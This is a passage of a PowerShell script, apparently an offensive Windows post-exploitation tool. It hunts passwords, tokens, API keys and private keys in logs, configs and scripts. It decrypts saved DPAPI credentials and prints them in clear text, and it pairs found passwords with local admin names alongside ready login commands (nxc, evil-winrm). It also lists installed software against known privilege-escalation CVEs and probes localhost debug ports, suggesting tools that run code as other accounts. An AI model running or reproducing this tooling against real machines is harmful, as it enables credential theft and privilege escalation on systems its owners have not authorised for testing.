if (Test-Path -LiteralPath $iisl) { $wl += @(Get-ChildItem -LiteralPath $iisl -Recurse -Force -Filter *.log | Where-Object { -not $_.PSIsContainer }) }
foreach ($p in @($script:UFiles -match '(?i)\\(access|error|ssl_request)(_log|\.log)(\.\d+)?$' | Select-Object -First 200)) { $i = Get-Item -LiteralPath $p -Force; if ($i) { $wl += $i } }
$wl = @($wl | Where-Object { Readable $_.FullName } | Sort-Object LastWriteTime -Descending)
if ($wl.Count) {
  Mid "web server logs you can read: $($wl.Count) files, newest $($wl[0].FullName)"
  $lh = @()
  foreach ($f in @($wl | Select-Object -First 5)) { foreach ($l in @(Get-Content -LiteralPath $f.FullName -TotalCount 20000 | Where-Object { $_ -match '(?i)[?&\s][^\s=&]*(pass|pwd|token|secret)[^\s=&]*=[^&\s]+' })) { $lh += "$($f.Name): $(Cut $l 200)" } }
  if ($lh.Count) { Hi 'Web log password' "a web server log holds a password or token in a query string ($($lh.Count) lines):"; Ind (Cap @($lh | Select-Object -Unique) 6) }
}
# plugin archives of a Java server (Minecraft Paper, Jenkins, Openfire and the like): a custom one may carry a service password inside
$jar = @($script:UFiles -match '(?i)\\plugins\\[^\\]+\.(jar|hpi|jpi)$' | Where-Object { Readable $_ })
if ($jar.Count) { Inf "$($jar.Count) plugin archives of a Java server you can read (unzip, then grep -ri pass): $((Cap ($jar | ForEach-Object { Rel $_ }) 6) -join ', ')" }
# the machine-wide web.config files of .NET sit under the Windows folder, which the walk skips
foreach ($f in @(Files @("$WIN\Microsoft.NET\Framework*\v*\Config\web.config"))) {
  $ls = @(Sel $f.FullName '(?i)connectionString=.*(password|pwd)=|<user name=.*password=' | ForEach-Object { Cut "$($_.Line)".Trim() 200 })
  if ($ls.Count) { Hi 'web.config password' "password in the .NET machine web.config $($f.FullName):"; Ind (Cap $ls 4) } else { Det ".NET machine web.config, no password: $($f.FullName)" }
}

Sec '10. Password lines in scripts and configuration files'
$Q = '["'']'
$PWRX = "(db_?pass(word)?|password|passwd|pwd|secret|api_?key|auth_?token)$Q* *(=>|[:=]) *$Q*[^`"' ;,)<>]{4,}"
$CMRX = "ConvertTo-SecureString\s+$Q[^`"']+$Q|net\s+use\s.*/user:\S+\s+\S+|cmdkey\s+/add\S*\s.*/pass|psexec\S*\s.*\s-p\s+\S+|plink\S*\s.*-pw\s+\S+|sqlcmd\s.*\s-P\s+\S+|schtasks\s.*/rp\s+\S+|wmic\s.*/password:\S+|sshpass\s+-p|://[^/:@\s`$]+:[^/:@\s`$]+@|(Password|Pwd)=[^;`"'\s<]{3,};|NetworkCredential\s*\(\s*$Q[^`"']+$Q\s*,\s*$Q[^`"']+$Q|<password>[^<]{3,}</password>|cpassword=`"[^`"]+`"|runas\s+/user:\S+\s.*\S|key=$Q[^`"']*(pass|pwd|secret)[^`"']*$Q\s+value=$Q[^`"']{3,}|<SS N=`"Password`">|Management\.Automation\.PSCredential|(mysqli?_connect|new\s+mysqli|new\s+PDO|pymysql\.connect|psycopg2\.connect|pyodbc\.connect|mysql\.connector\.connect|DBI->connect)\s*\([^)]*$Q[^`"']+$Q\s*,\s*$Q[^`"']+$Q|(?-i:\bAKIA[0-9A-Z]{16}\b)|(?-i:\bxox[abprs]-[0-9A-Za-z-]{10,})|-----BEGIN [A-Z ]*PRIVATE KEY-----|^\s*(enable|username\s+\S+)\s.*(secret|password)\s+\d\s+\S+"
$EXRX = "^\s*(#|//|;|REM\s|'|<!--|\*)|(=>|[:=])\s*$Q?(true|false|yes|no|none|null|nil|required|optional|password|passwd|\*+|x{3,}|changeme|your.?password.*|<.*>|\{.*\}|%.*%)$Q?\s*[,;)]?\s*`$|\`$_(POST|GET|REQUEST)|getenv|Read-Host|Get-Credential|<input|placeholder|PasswordChar|password(box|field|label|hint|reset|policy|length|strength|expir|age|history|complex)|(=>|[:=])\s*(\`$|args|params|request|self\.|this\.|config\.|options\.|settings\.|form\.|\w+\.Text|\w+\()"
$CODE = '(?i)\.(ps1|psm1|py|php|cs|vb|js|ts|sh|pl|rb|java|asp|aspx|ashx|cshtml)$'
$LIT = "(=>|[:=])\s*$Q[^`"'`$<>{} ]{4,}"
# domain account names in a script or config (CORP\name, name@corp.local): names for the user list, and a hint whose password the file holds
$nb = @(); foreach ($x in @("$env:USERDOMAIN", "$(Reg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' 'CachePrimaryDomain')", ("$script:Domain" -replace '\..*$', ''))) { if ($x -and $x.ToLower() -ne "$env:COMPUTERNAME".ToLower() -and $x -ne 'WORKGROUP' -and $nb -notcontains $x.ToUpper()) { $nb += $x.ToUpper() } }
$dacc = @{}; $dord = @()
$DOMRX = DomRx $nb $script:Domain
# a SecureString that ConvertFrom-SecureString or Export-Clixml saved: a DPAPI blob in hex, it opens only for the account that made it, on this host
$DPRX = '01000000d08c9ddf0115d1118c7a00c04fc297eb[0-9a-f]{64,}'
# $DPB64: the same kind of blob as base64, the way a .NET program, RDCMan or SSMS keeps a password in its settings file
$pats = @($PWRX, $CMRX, $DPRX, $DPB64); if ($DOMRX) { $pats += $DOMRX }
$files = @(); if ($script:UFiles.Count) { $files = @(@(@($script:UFiles -match '(?i)\.(ps1|psm1|bat|cmd|vbs|txt|xml|clixml|ini|config|conf|cfg|cnf|json|ya?ml|properties|php|asp|aspx|ashx|cs|vb|py|sh|sql|inf|env|reg|kix|pl)$|\\\.env$') -notmatch $PRUNE) -notmatch ('(?i)^' + [regex]::Escape($Root) + 'Users\\[^\\]+\\AppData\\(Local|LocalLow)\\|\.min\.js$')) }
if ($files.Count -gt 20000) { $files = $files[0..19999] }
$files = @($files | Sort-Object { $_.Split('\').Count })
$sw = Get-Date; $nl = 0; $nf = 0; $ns = 0
# a password line within 3 lines of the name of a local admin account is a login to try, not only a line to read
$AdmN = @(@($adm) | ForEach-Object { ("$_" -replace '^.*\\', '').Trim() } | Where-Object { $_ -and $_ -notmatch '(?i)^(domain admins|enterprise admins)$' })
function AdmNear($p, $hits) {
  if (-not $AdmN.Count -or -not $hits.Count) { return $null }
  $ln = @(Get-Content -LiteralPath $p -ErrorAction SilentlyContinue)
  foreach ($h in $hits) {
    $lo = $h.LineNumber - 4; if ($lo -lt 0) { $lo = 0 }; $up = $h.LineNumber + 2; if ($up -gt $ln.Count - 1) { $up = $ln.Count - 1 }; if ($up -lt $lo) { continue }
    $win = $ln[$lo..$up] -join ' '
    foreach ($n in $AdmN) { if ($win -match ('(?i)(^|[^\w])' + [regex]::Escape($n) + '([^\w]|$)')) { return @($n, $h.LineNumber) } }
  }
  $null
}
foreach ($p in $files) {
  if (((Get-Date) - $sw).TotalSeconds -gt 150 -or $nl -ge 150 -or $nf -ge 6000) { Inf "... the search stopped after $nf of $($files.Count) files (limit: 150 seconds, 150 lines)"; break }
  $nf++
  $f = Get-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue; if (-not $f -or $f.Length -gt 300kb -or $f.Length -eq 0) { continue }
  $found = @(Sel $p $pats)
  $hits = @($found | Where-Object { ($_.Line -match $PWRX -or $_.Line -match $CMRX) -and $_.Line -notmatch $EXRX -and ($p -notmatch $CODE -or $_.Line -match $LIT -or $_.Line -match $CMRX) } | Select-Object -First 6)
  if ($DOMRX) { foreach ($h in $found) { foreach ($da in @(DomAccts $h.Line $DOMRX)) { if (-not $dacc.ContainsKey($da)) { $dacc[$da] = 1; $dord += "$da (${p}:$($h.LineNumber))" } } } }
  $dp = @($found | Where-Object { $_.Line -match $DPRX } | Select-Object -First 1)
  if ($dp.Count) {
    $pu = ''; $pw = $null
    # read with the key of this account, the way the file is meant to be opened. Another account's blob does not open and stays a line
    if ($Full) {
      try { $o = if ($PS2) { Import-Clixml -Path (Esc $p) -ErrorAction Stop } else { Import-Clixml -LiteralPath $p -ErrorAction Stop }; if ($o -is [Management.Automation.PSCredential]) { $pu = $o.UserName; $pw = $o.GetNetworkCredential().Password } elseif ($o -is [Security.SecureString]) { $pw = (New-Object Management.Automation.PSCredential 'x', $o).GetNetworkCredential().Password } } catch { $pw = $null }
      if (-not $pw -and "$($dp[0].Line)".Trim() -match '^[0-9a-fA-F]+$') { try { $pw = (New-Object Management.Automation.PSCredential 'x', (ConvertTo-SecureString "$($dp[0].Line)".Trim() -ErrorAction Stop)).GetNetworkCredential().Password } catch { $pw = $null } }
    }
    if ($pw) { Hi 'SecureString file' "${p}: a saved credential (SecureString under DPAPI) that this account opens: $(if ($pu) { "user $pu, " })password $pw" }
    elseif (-not $Full) { Mid "${p}:$($dp[0].LineNumber): a saved credential (SecureString under DPAPI), not opened from here: ConstrainedLanguage allows no call that opens it. It opens for the account that saved it, on this host. From a FullLanguage shell$(if ($script:PS2Eng) { ' (powershell -version 2 gives one here)' }): (Import-Clixml <file>).GetNetworkCredential().Password" }
    else { Mid "${p}:$($dp[0].LineNumber): a saved credential (SecureString under DPAPI) that this account cannot open: it opens for the account that saved it, on this host. As that account: (Import-Clixml <file>).GetNetworkCredential().Password, or for a bare hex line (New-Object Management.Automation.PSCredential 'x', (Get-Content <file> | ConvertTo-SecureString)).GetNetworkCredential().Password" }
  }
  $db = @($found | Where-Object { $_.Line -cmatch $DPB64 } | Select-Object -First 1)
  if ($db.Count -and -not $script:Looted.ContainsKey($p.ToLower())) {
    $lo = @(LootFile $p (Owner $p))
    if ($lo.Count) { $lo } elseif (-not $Full) { Mid "${p}:$($db[0].LineNumber): a value under DPAPI (base64), not opened: ConstrainedLanguage allows no call that opens it. From a FullLanguage shell as the account that saved it wincheck prints it" }
  }
  $an = AdmNear $p $hits
  if ($an) { Hi 'Password next to an admin account' "password next to the local admin account $($an[0]) in ${p}:$($an[1]): try it, nxc smb <this host> -u $($an[0]) -p '<password>' --local-auth (Pwn3d! = admin), or RDP / evil-winrm with it" }
  # 3 lines of a file and 12 lines in all are shown: the rest is in the lists file
  # a file whose lines section 8 opened or section 9 printed keeps its raw lines in the lists file: the 12 shown lines belong to files nothing has named yet
  $old = ($script:Looted[$p.ToLower()] -eq 2) -or $script:Told.ContainsKey($p.ToLower())
  $hi = 0; foreach ($h in $hits) { $nl++; $hi++; $t = "${p}:$($h.LineNumber): $(Cut $h.Line.Trim() 170)"; if (-not $old -and $hi -le 3 -and $ns -lt 12) { $ns++; Ind $t } else { DInd $t } }
}
if ($nl -eq 0) { Det "none in $nf files" } elseif ($nl -gt $ns) { Inf "$($nl - $ns) more password lines: in the lists file" }
if ($dord.Count) { Mid "$($dord.Count) domain account names in scripts and configs: $((Cap $dord 10) -join ', '). Put them in users.txt; a password in the same file is the first one to try for that account" }

Sec '11. Programs, servers, ports and processes'
$un = 'Microsoft\Windows\CurrentVersion\Uninstall\*'
$progs = @(Get-ItemProperty "HKLM:\SOFTWARE\$un", "HKLM:\SOFTWARE\WOW6432Node\$un", "HKCU:\SOFTWARE\$un" | Where-Object { $_.DisplayName -and "$($_.Publisher)" -notmatch 'Microsoft' -and -not $_.SystemComponent } | Sort-Object DisplayName, DisplayVersion -Unique)
if ($progs.Count) {
  Inf "installed programs, not from Microsoft ($($progs.Count)): $((Cap @($progs | ForEach-Object { "$($_.DisplayName) $($_.DisplayVersion)".Trim() }) 20) -join '; ')"
  Det 'the same programs with their folders:'; DInd ($progs | ForEach-Object { "$($_.DisplayName)  $($_.DisplayVersion)$(if ($_.InstallLocation) { "  | $($_.InstallLocation)" })" })
}
else { Det 'no installed program outside Microsoft in the registry (a program copied by hand shows in section 14)' }

# products with a known route. Column 2 = the first fixed version: an installed version at or above it is not printed.
# With a fixed version the line is a [k]. Without one it is a plain note: the route is a feature of the product, not a bug of one version
$KP = @(
  @('GitStack', '2.3.11', 'GitStack: 2.3.10 has an unauthenticated RCE that writes a PHP shell (EDB 43777)'),
  @('LibreOffice', '7.5.3', 'LibreOffice: before 7.4.7 and 7.5.3 an .odt runs a command when a user opens it (CVE-2023-2255); a writable macro security policy key unlocks macros'),
  @('Velociraptor', '', 'Velociraptor: a readable server.config.yaml or API client config gives execve as SYSTEM'),
  @('CloudMe', '1.11.3', 'CloudMe: 1.11.2 has an overflow on localhost port 8888 (EDB 48389): forward the port'),
  @('NSClient', '0.5.2.36', 'NSClient++: 0.5.2.35 lets the web password holder add an external script that runs as SYSTEM (EDB 46802); the password is in nsclient.ini'),
  @('Check.?MK', '2.2.1', 'Checkmk agent: before 2.2.0p23 a repair (msiexec /fa) runs a planted cmd file from the Windows Temp folder as SYSTEM (CVE-2024-0670)'),
  @('Lansweeper', '', 'Lansweeper: a deployment package runs a command as SYSTEM on scanned hosts; scanning credentials sit in the web console'),
  @('jamovi', '1.6.19', 'jamovi: up to 1.6.18 a column name in an .omv file runs script when a user opens it (CVE-2021-28079)'),
  @('Ghostscript', '10.01.2', 'Ghostscript: before 10.01.2 an EPS file runs a command when it is processed (CVE-2023-36664)'),
  @('Druva|inSync', '6.6.4', 'Druva inSync: up to 6.6.3 the RPC port 6064 on localhost runs commands as SYSTEM (EDB 48505, 49211)'),
  @('BarracudaDrive', '6.6', 'BarracudaDrive: 6.5 has a writable program folder, swap bd.exe (EDB 48789)'),
  @('H2 (Console|Database)', '', 'H2 database console: user sa with an empty password, then a JNI alias runs commands (EDB 49384)'),
  @('HP Power Manager', '', 'HP Power Manager: login overflow to SYSTEM (EDB 10099), default login admin:admin'),
  @('Jenkins', '', 'Jenkins: the /script console runs Groovy as the service account; credentials.xml decrypts with master.key and hudson.util.Secret'),
  @('Splunk', '', 'Splunk: an admin login uploads an app whose script runs as the service account (often SYSTEM)'),
  @('Tomcat', '', 'Tomcat: tomcat-users.xml holds the manager login; a WAR deploy runs as the service account (often SYSTEM)'),
  @('PRTG', '18.2.39', 'PRTG: before 18.2.39 a notification with Execute Program injects a command as SYSTEM (CVE-2018-9276); old configuration files hold the password'),
  @('XAMPP', '7.4.4', 'XAMPP: before 7.4.4 any user may set the editor in xampp-control.ini, it runs when an admin opens a log from the control panel (CVE-2020-11107, EDB 50337)'),
  @('PDF24', '11.15.2', 'PDF24 Creator: up to 11.15.1 the MSI repair (msiexec /fa) opens a SYSTEM console that an oplock holds open (CVE-2023-49147), needs a desktop session'),
  @('Veeam', '12.0.0.1420', 'Veeam Backup: before 12.0.0.1420 P20230223 port 9401 gives the stored credentials and commands as SYSTEM (CVE-2023-27532)'),
  @('UniFi.?Video', '3.8.0', 'UniFi Video: 3.7.3 and older start taskkill.exe from the ProgramData unifi-video folder as SYSTEM when the service stops, and Users can write there (CVE-2016-6914)'),
  @('Wing FTP', '', 'Wing FTP Server: the admin panel (port 5466) runs Lua as SYSTEM; the admin login is in Data\_ADMINISTRATOR\admins.xml'),
  @('VSStandardCollectorService', '', 'Visual Studio: VSStandardCollectorService150 gives SYSTEM by a file permission reset on versions before the January 2024 fix (CVE-2024-20656)'),
  @('Remote Mouse', '3.009', 'Remote Mouse: 3.008 opens a file dialog as SYSTEM from its tray icon (EDB 50047), needs a desktop session'),
  @('Razer Synapse', '', 'Razer Synapse: the RzUtility.Elevator COM object starts a program elevated (reg query HKCR\RzUtility.Elevator /s)'),
  @('Oracle Database|OracleService\w*|OracleOraDB\w*|Oracle\w*TNSListener', '', 'Oracle Database: a SYSDBA login writes and runs files as the service account'),
  @('MySQL|MariaDB', '', 'MySQL or MariaDB: when the service runs as SYSTEM, a root login writes files (into dumpfile) or loads a UDF; a DLL write plus WerTrigger gives SYSTEM'),
  @('MSSQL(\$\w+|SERVER)', '', 'Microsoft SQL Server: a sysadmin login runs xp_cmdshell as the service account, which holds SeImpersonate (then a potato); look at impersonation and linked servers too'),
  @('hMailServer', '', 'hMailServer: hMailServer.ini holds the admin hash (MD5) and the database password (Blowfish, fixed key)'),
  @('FileZilla Server', '', 'FileZilla Server: the admin interface listens on localhost port 14147; old versions have no admin password, so a port forward gives every FTP account and home folder'),
  @('TeamViewer', '15.0', 'TeamViewer: version 7 to 14 keeps passwords under a fixed AES key in the registry (CVE-2019-18988)'),
  @('Argus Surveillance', '', 'Argus Surveillance DVR 4.0: directory traversal on port 8080 and a weak password encoding in DVRParams.ini (EDB 45296, 50130)'),
  @('AnyDesk', '6.3.3', 'AnyDesk: before 6.2.6 and 6.3.3 the Open Chat Log link in the window of an accepted session opens Notepad elevated (CVE-2021-40854), needs a desktop session'),
  @('AnyDesk', '', 'AnyDesk: C:\ProgramData\AnyDesk holds service.conf (a pwd_hash line = unattended access has a password) and ad_svc.trace (the hosts that connected)'),
  @('System ?Scheduler|Splinterware', '', 'Splinterware System Scheduler: its Events folder names the program a timer starts as SYSTEM; the program folder is often writable'),
  @('Zabbix', '', 'Zabbix agent: EnableRemoteCommands=1 or a UserParameter in zabbix_agentd.conf runs commands as SYSTEM'),
  @('PaperCut', '22.0.9', 'PaperCut NG or MF: before 20.1.7, 21.2.11 and 22.0.9 the admin scripting is reachable without a login and runs as SYSTEM (CVE-2023-27350)'),
  @('ManageEngine', '', 'ManageEngine: the product runs as SYSTEM and most have a public RCE (searchsploit manageengine <product>)'),
  @('Sync ?Breeze|Disk ?Pulse|Disk ?Sorter|Dup ?Scout|VX ?Search|Disk ?Savvy', '', 'Flexense product (Sync Breeze, Disk Pulse and the like): its web server has a known overflow and the service runs as SYSTEM (searchsploit <name> <version>)'),
  @('Iperius', '', 'Iperius Backup: a backup job runs a program before or after the job as the service account (EDB 46863)'),
  @('KeePass', '2.54', 'KeePass: before 2.54 the master password leaks from a process dump (CVE-2023-32784); a writable KeePass.config.xml adds a trigger that exports the database'),
  @('TeamCity', '', 'TeamCity: a build step runs as the agent account; the super user token is in teamcity-server.log'),
  @('Gitea|Gogs', '', 'Gitea or Gogs: app.ini holds the database login; a git hook runs commands as the service account'),
  @('Erlang|RabbitMQ|CouchDB', '', 'Erlang node: the .erlang.cookie file gives command execution as the service account'),
  @('Redis', '', 'Redis: when it runs as SYSTEM, CONFIG SET dir and dbfilename write a file anywhere'),
  @('PostgreSQL', '', 'PostgreSQL: a superuser login runs COPY ... TO PROGRAM as the service account'),
  @('SmarterMail', '', 'SmarterMail: builds before 6985 expose .NET remoting on port 17001 and it runs as SYSTEM (CVE-2019-7214)'),
  @('Total Commander', '', 'Total Commander: wcx_ftp.ini holds FTP passwords in a weak encoding'),
  @('Thunderbird', '', 'Thunderbird: saved mail passwords are in logins.json and key4.db of the profile (Kali: python3 ~/Tools/firefox_decrypt.py <copy of the profile folder>)'),
  @('PaperStream', '1.42.0.5686', 'PaperStream IP (TWAIN): before 1.42.0.5686 its service loads UninOldIS.dll from the system PATH as SYSTEM (CVE-2018-16156): a writable PATH folder is enough'),
  @('StandaloneRunner', '', 'Windows Kits: StandaloneRunner.exe reads command.txt from a work folder; where a privileged task starts it, a writable work folder runs your command'),
  @('Netskope', '', 'Netskope Client: below R129 a local user makes it enroll to a rogue server and push an update that runs as SYSTEM (CVE-2025-0309); the first fix was bypassed later, so check the newest advisory'),
  @('DriverHub', '', 'ASUS DriverHub: ADU.exe answers on 127.0.0.1:53000 and runs UpdateApp and Reboot for any caller that fakes the driverhub.asus.com origin'),
  @('ASUS.?Update|UpdateApp', '', 'ASUS UpdateApp: it only checks the signer name string of the program it runs, so a cloned certificate runs as SYSTEM'),
  @('MSI Center', '', 'MSI Center: its SYSTEM service copies and then runs an update file (CMD_AutoUpdateSDK) with a race between the two, and takes commands over a local TCP port'),
  @('Acer.?Control.?Cent', '', 'Acer Control Centre: its SYSTEM service runs programs for named-pipe clients with an impersonation level the client picks'),
  @('Lenovo Vantage', '', 'Lenovo Vantage: its add-in broker trusts any DLL signed by Lenovo, so an old signed add-in with a bug runs as SYSTEM'),
  @('Razer Synapse', '', 'Razer Synapse 4: a COM elevator helper validates its caller in user mode only'),
  @('AOMEI', '', 'AOMEI: the updater and notification configs pick an archive and run it; control of those responses runs code as SYSTEM'),
  @('Steam', '', 'Steam Client Service: a shared memory file that every user may open hands out pipe handles of the SYSTEM service'),
  @('Notepad\+\+', '', 'Notepad++: plugins\<name>\<name>.dll loads in the account that starts it, and the WinGUp updater (updater\gup.exe) of old versions trusts an unsigned download'),
  @('Azure Pipelines|vstsagent|Azure DevOps Agent', '', 'Azure Pipelines self-hosted agent: a pipeline that you may edit and queue runs on this agent in the account of the agent service'),
  @('ADSync|Azure AD Connect|Entra Connect', '', 'Microsoft Entra Connect Sync: the connector passwords sit encrypted in the ADSync database; the ADSync account or a local admin decrypts them, and the connector account often may sync passwords (DCSync)')
)
# 1 when version a is below version b (numbers between dots, compared left to right)
function VerLess($a, $b) {
  $x = @("$a".Split('.')); $y = @("$b".Split('.'))
  $n = $x.Count; if ($y.Count -gt $n) { $n = $y.Count }
  for ($i = 0; $i -lt $n; $i++) {
    $p = 0; $q = 0; if ($i -lt $x.Count -and $x[$i] -match '^\d+') { $p = [int]$matches[0] }; if ($i -lt $y.Count -and $y[$i] -match '^\d+') { $q = [int]$matches[0] }
    if ($p -lt $q) { return $true }; if ($p -gt $q) { return $false }
  }
  $false
}
$hay = @(); foreach ($p in $progs) { $hay += "$($p.DisplayName) $($p.DisplayVersion)" }
foreach ($d in $script:UDirs) { $hay += ($d -replace '^.*\\', '') }
foreach ($s in $script:Svc3) { $hay += $s }
foreach ($r in $KP) {
  $m = @($hay | Where-Object { $_ -match "(?i)(^|[^a-z])($($r[0]))([^a-z]|$)" } | Select-Object -First 1); if (-not $m.Count) { continue }
  $ver = ''; $all = [regex]::Matches($m[0], '\d+(\.\d+)+'); if ($all.Count) { $ver = $all[$all.Count - 1].Value }
  if (-not $r[1]) { Inf "note, $($r[2])  [seen: $(Cut $m[0] 60)]" }
  elseif (-not $ver) { Ker "$($r[2])  [seen: $(Cut $m[0] 60), version not read]" }
  elseif (VerLess $ver $r[1]) { Ker "$($r[2])  [installed: $ver, fixed in $($r[1])]" }
}


# who runs what. tasklist gives the account by column position, in every display language
$own = @{}
foreach ($t in @(tasklist /v /fo csv /nh 2>$null | ConvertFrom-Csv -Header a, b, c, d, e, f, g, h, i)) { if ($t.b -match '^\d+$') { $own[$t.b] = "$($t.g)" } }
$script:OwnOk = ($own.Count -gt 0)
$procs = @(Wmi Win32_Process)
# no WMI: Get-Process gives the name, the id and, for your own programs only, the path
if (-not $procs.Count) { $procs = @(Get-Process | ForEach-Object { New-Object PSObject -Property @{ Name = "$($_.ProcessName).exe"; ProcessId = $_.Id; ExecutablePath = $_.Path; CommandLine = $null } }) }
if (-not $script:OwnOk) { NotRead 'the account of each running program (tasklist /v and WMI are refused)' 'the programs are listed without their account below; whoami in a shell of each, or an interactive logon, tells them apart' }
$pn = @{}; foreach ($p in $procs) { $pn["$($p.ProcessId)"] = $p.Name }
function Mine($acct) { $a = "$acct".ToLower(); ($a -eq $MyName.ToLower() -or $a -eq "$env:USERDOMAIN\$env:USERNAME".ToLower()) }

# web roots: a file you put there runs as the web server account
$roots = @("$SD\inetpub\wwwroot", "$SD\xampp\htdocs", "$SD\wamp\www", "$SD\wamp64\www", "$SD\Apache24\htdocs", "$SD\nginx\html")
if (Test-Path $ah) { foreach ($l in @(Get-Content $ah | Where-Object { $_ -match 'physicalPath="([^"]+)"' })) { if ($l -match 'physicalPath="([^"]+)"') { $roots += (Expand $matches[1]) } } }
foreach ($c in @($script:UFiles | Where-Object { $_ -match '(?i)\\conf\\(httpd|httpd-vhosts|extra\\httpd-vhosts)\.conf$' } | Select-Object -First 6)) {
  foreach ($l in @(Get-Content -LiteralPath $c | Where-Object { $_ -match '^\s*DocumentRoot\s+"?([^"]+)"?' })) { if ($l -match '^\s*DocumentRoot\s+"?([^"]+?)"?\s*$') { $roots += ($matches[1] -replace '/', '\') } }
}
$websvc = ''; foreach ($p in $procs) { if ($p.Name -match '(?i)^(httpd|nginx|w3wp|php-cgi|tomcat\d*|caddy|node|java|javaw)\.exe$') { $o = $own["$($p.ProcessId)"]; if ($o -and $o -ne 'N/A' -and -not (Mine $o)) { $websvc = "$($p.Name) runs as $o"; break } elseif (-not $o -or $o -eq 'N/A') { $websvc = "$($p.Name) runs as another account" } } }
$seenr = @{}
foreach ($r in $roots) {
  if (-not $r -or $seenr.ContainsKey($r.ToLower()) -or -not (Test-Path -LiteralPath $r)) { continue }; $seenr[$r.ToLower()] = 1
  $w = AclWrite $r
  if ($AdminFull) { Inf "web root: $r" }
  elseif ($w -and $websvc -and $MyName -notmatch '(?i)^(iis apppool|nt service|nt authority)\\') { Hi 'Writable web root' "you can write the web root $r ($w) and $websvc`: a web shell there runs as that account (a service account holds SeImpersonate: then a potato)" }
  elseif ($w) { Mid "you can write the web root $r ($w)$(if ($websvc) { ", $websvc" })" }
  else { Inf "web root, not writable for you: $r" }
  # an upload folder you may delete and create again can become a junction into a served folder (bits: 0x10000 delete, 0x40 delete a child)
  if (-not $AdminFull) {
    foreach ($u in @(Get-ChildItem -LiteralPath $r -Force | Where-Object { $_.PSIsContainer -and $_.Name -match '(?i)^(uploads?|files|media|attachments?|tmp|temp|import)$' })) {
      $wu = AclWrite $u.FullName 0x10000; if (-not $wu) { $wu = AclWrite $r 0x40 }
      if ($wu -and (AclWrite $r 4)) { Mid "upload folder $($u.FullName): you may replace it with a junction ($wu); when the app writes an upload there, the file lands where the junction points (a served folder runs it as $(if ($websvc) { $websvc } else { 'the web server account' }))" }
    }
  }
}

# listening TCP ports. A line whose remote end is 0.0.0.0:0 or [::]:0 listens, in every display language
$PH = @{ '21' = 'FTP'; '22' = 'SSH'; '25' = 'SMTP'; '80' = 'HTTP'; '443' = 'HTTPS'; '1433' = 'MSSQL'; '1521' = 'Oracle'; '3306' = 'MySQL'; '5432' = 'PostgreSQL'; '5900' = 'VNC'; '6064' = 'Druva inSync'; '6379' = 'Redis'
  '53000' = 'ASUS DriverHub (ADU.exe)'; '8080' = 'HTTP'; '8443' = 'HTTPS (NSClient++ uses it)'; '8888' = 'CloudMe uses it'; '9401' = 'Veeam'; '14147' = 'FileZilla Server admin'; '17001' = '.NET remoting'; '27017' = 'MongoDB'; '4369' = 'Erlang port mapper'; '5466' = 'Wing FTP admin'; '8000' = 'HTTP'; '8089' = 'Splunk'; '9200' = 'Elasticsearch'; '2049' = 'NFS'; '11211' = 'memcached' }
$lp = @{}; $lpo = @{}; $wide = @{}; $udp = @{}
# a UDP service does not show in a TCP scan: the ones that are not Windows plumbing are named
$UH = @{ '53' = 'DNS'; '69' = 'TFTP'; '111' = 'RPC port mapper'; '161' = 'SNMP'; '623' = 'IPMI'; '1434' = 'SQL Server browser'; '2049' = 'NFS'; '5060' = 'SIP' }
foreach ($l in @(netstat.exe -ano 2>$null)) {
  $t = @("$l".Trim() -split '\s+')
  if ($t.Count -eq 4 -and $t[0] -eq 'UDP' -and $t[1] -match '^(.+):(\d+)$' -and $matches[1] -notmatch '^(127\.|\[::1\]|\[fe80)') { $udp[$matches[2]] = "$($pn[$t[3]]) (pid $($t[3]))" }
  if ($t.Count -lt 5 -or $t[0] -ne 'TCP' -or $t[2] -notmatch '^(0\.0\.0\.0|\[::\]):0$') { continue }
  if ($t[1] -notmatch '^(.+):(\d+)$') { continue }
  $ad = $matches[1]; $po = $matches[2]; $who = "$($pn[$t[4]]) (pid $($t[4])$(if ($own[$t[4]] -and $own[$t[4]] -ne 'N/A') { ", $($own[$t[4]])" }))"
  if ($ad -match '^(127\.|\[::1\])') { $lp[$po] = $who; $lpo[$po] = "$($own[$t[4]])" } else { $wide[$po] = $who }
}
# a debug port answers in its own way: a DevTools port (Chrome, Edge, Electron, CEF, node --inspect) returns a JSON with
# webSocketDebuggerUrl for GET /json/version, a Java debug port (JDWP) echoes its handshake. One short TCP talk per port, FullLanguage only.
function TcpAsk($po, $send, $max) {
  $r = ''
  try {
    $c = New-Object System.Net.Sockets.TcpClient; $ar = $c.BeginConnect('127.0.0.1', [int]$po, $null, $null)
    if ($ar.AsyncWaitHandle.WaitOne(400) -and $c.Connected) {
      $s = $c.GetStream(); $s.ReadTimeout = 700; $s.WriteTimeout = 700
      $b = [Text.Encoding]::ASCII.GetBytes($send); $s.Write($b, 0, $b.Length)
      $buf = New-Object byte[] $max; $n = 0; try { $n = $s.Read($buf, 0, $max) } catch { }
      if ($n -gt 0) { $r = [Text.Encoding]::ASCII.GetString($buf, 0, $n) }
    }
    $c.Close()
  } catch { }
  $r
}
function DebugPort($po, $prog) {
  if (-not $Full) { return '' }
  if ((TcpAsk $po "GET /json/version HTTP/1.1`r`nHost: 127.0.0.1:$po`r`nConnection: close`r`n`r`n" 2048) -match 'webSocketDebuggerUrl') { return 'DevTools' }
  if ("$prog" -match '(?i)^(java|javaw|tomcat\d*|prunsrv|jenkins|elasticsearch|wrapper)' -and (TcpAsk $po 'JDWP-Handshake' 14) -eq 'JDWP-Handshake') { return 'JDWP' }
  ''
}
# a port that only this host can reach, held by another account: your scan from Kali never saw it
$nlo = 0; $minelo = @()
foreach ($po in @($lp.Keys | Sort-Object { [int]$_ })) {
  if ($wide.ContainsKey($po)) { continue }
  if (Mine $lpo[$po]) { $minelo += "$po $($lp[$po])"; continue }
  $nlo++; Mid "port $po listens on localhost only: $($lp[$po])$(if ($PH[$po]) { "  [$($PH[$po])]" })"
  $dbg = DebugPort $po $lp[$po]
  if ($dbg -eq 'DevTools') { Hi 'Debug port' "port $po is a DevTools debug port of $($lp[$po]): cefdebug.exe lists it and runs code in that program, as its account (cefdebug.exe --url ws://127.0.0.1:$po/<id> --code ...)" }
  if ($dbg -eq 'JDWP') { Hi 'Debug port' "port $po is a Java debug port (JDWP) of $($lp[$po]): forward it to Kali, then jdwp-shellifier.py -t 127.0.0.1 -p <port> --cmd runs a command as that account" }
}
if ($nlo) { Inf '  reach such a port from Kali with a port forward (chisel, or ssh -L), then scan it like a new service' }
if ($minelo.Count) { Det "localhost ports of your own programs: $((Cap $minelo 12) -join ', ')" }
$dullp = '^(135|139|445|5040|5357|7680|47001)$'
